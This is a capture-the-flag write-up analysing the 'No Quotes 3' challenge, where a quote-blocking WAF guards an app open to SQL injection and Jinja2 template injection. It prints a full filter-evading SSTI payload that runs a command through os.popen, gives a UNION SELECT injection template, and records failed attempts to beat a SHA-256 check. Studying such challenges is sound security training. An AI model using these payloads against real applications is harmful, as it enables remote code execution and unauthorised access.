# No Quotes 3 - Solution Analysis

## Challenge Summary

- **WAF blocks**: `'`, `"`, `.` (single quote, double quote, period)
- **SQL Injection**: Vulnerable query with user input directly interpolated
- **Double Check**: `username == row[0]` AND `sha256(password) == row[1]`
- **SSTI**: `render_template_string()` with user-controlled session data

## Solution Components

### 1. SSTI Payload (COMPLETE ✓)

The SSTI payload executes `/readflag` without using quotes or periods:

```jinja2
{%set p=lipsum|string%}{%set d=dict|string%}{%set u=p[18]%}{%set ar=p[15]~p[14]~p[10]~p[27]%}{%set it=p[6]~p[5]~p[11]~p[23]~p[27]%}{%set ritems=(request|attr(ar)|attr(it)()|list)%}{%set b=ritems[0][0]%}{%set gl=u~u~p[10]~p[19]~p[7]~b~p[15]~p[19]~p[27]~u~u%}{%set gi=u~u~p[10]~p[11]~p[5]~p[6]~p[5]~p[11]~p[23]~u~u%}{%set os=p[7]~p[27]%}{%set fi=u~u~p[1]~p[6]~p[19]~p[11]~u~u%}{%set po=p[26]~p[7]~p[26]~p[11]~p[3]%}{%set re=p[14]~p[11]~p[15]~d[8]%}{%set rf=p[14]~p[11]~p[15]~d[8]~p[1]~p[19]~p[15]~p[10]%}{%set sl=(lipsum|attr(gl)|attr(gi)(os)|attr(fi))[0]%}{%set cmd=sl~rf%}{{lipsum|attr(gl)|attr(gi)(os)|attr(po)(cmd)|attr(re)()}}
```

**Key techniques:**
- Extract characters from `lipsum|string` (indexes: f=1, n=3, c=4, t=5, i=6, o=7, g=10, e=11, r=14, a=15, _=18, l=19, m=23, p=26, s=27)
- Get 'b' from `request.args` by visiting `/home?b=1`
- Get 'd' from `dict|string` at index 8
- Get '/' from `os.__file__[0]`
- Use `~` for string concatenation and `|attr()` for attribute access

### 2. SQL Injection Structure (WORKS)

The vulnerable query:
```sql
SELECT username, password FROM users WHERE username = ('{username}') AND password = ('{password}')
```

We can UNION SELECT to return custom values:
```
username: SSTI_PAYLOAD
password: ) UNION SELECT 0x{ssti_hex}, 0x{hash}-- -
```

This returns `row[0] = SSTI_PAYLOAD` and `row[1] = hash`.

**Key finding:** test:test login WORKS on the live server, confirming the database stores password hashes.

### 3. The Double Check Problem (THE CORE BLOCKER)

The check at line 101:
```python
if not username == row[0] or not hashlib.sha256(password.encode()).hexdigest() == row[1]:
```

**Requirements:**
1. `username == row[0]` ✓ (username = SSTI, row[0] = SSTI via UNION)
2. `sha256(password) == row[1]` ← THE PROBLEM

**The Quine Issue:**
- password = injection string containing the hash H
- We need row[1] = H = sha256(password)
- But password = `prefix + H + suffix`
- This creates: H = sha256(prefix + H + suffix)
- This is a fixed-point equation for SHA256, which has no known solutions

## Attempted Bypasses

| Approach | Result |
|----------|--------|
| Fixed-point iteration | No convergence (avalanche effect) |
| MySQL SHA2() dynamic computation | Still requires quine |
| Subquery for password | sha256(injection) ≠ sha256("test") |
| NULL/empty hash | Comparison always False |
| CONVERT/CAST for type matching | Types match but values don't |
| Type confusion (bytes vs str) | CONVERT fixes type but not value |
| Partial hash match | Requires full 64-char match |
| Unicode quote variants | Not interpreted as SQL delimiters |
| Operator precedence tricks | Works as documented |
| GROUP_CONCAT/aggregates | Still hash mismatch |
| Boolean/integer values | Comparison fails |
| Username injection | username ≠ row[0] |

## Mathematical Analysis

The equation `H = sha256(prefix + H + suffix)` where:
- prefix = `) UNION SELECT 0x{ssti_hex}, 0x`
- suffix = `-- -`
- H = 64-character hex string

For SHA256:
- Output space: 2^256 possible values
- Probability of random fixed point: 2^(-256) ≈ 0
- No fixed points are known for SHA256
- The avalanche effect ensures no iterative convergence

## What's Needed to Complete

The solution requires either:
1. Finding a SHA256 fixed-point (computationally infeasible)
2. Finding a collision where sha256(injection) = sha256("test") (unknown for SHA256)
3. A backdoor or hidden mechanism in the challenge
4. An alternative attack vector that bypasses the login entirely
5. Information disclosure to leak the Flask secret key (not found)

## Files

- `exploit.py` - Main exploit script
- `test_ssti*.py` - SSTI payload testing scripts
- `solve_quine.py` - Quine analysis
- `test_server.py` - Live server testing

## Server Observations

- Server: https://no-quotes-3-ee6969ca0bfbd43a.chals.uoftctf.org/
- test:test login works (database stores hashes, not plaintext)
- All SQL injection attempts return "Invalid credentials" due to hash mismatch
- SSTI payload verified to work locally
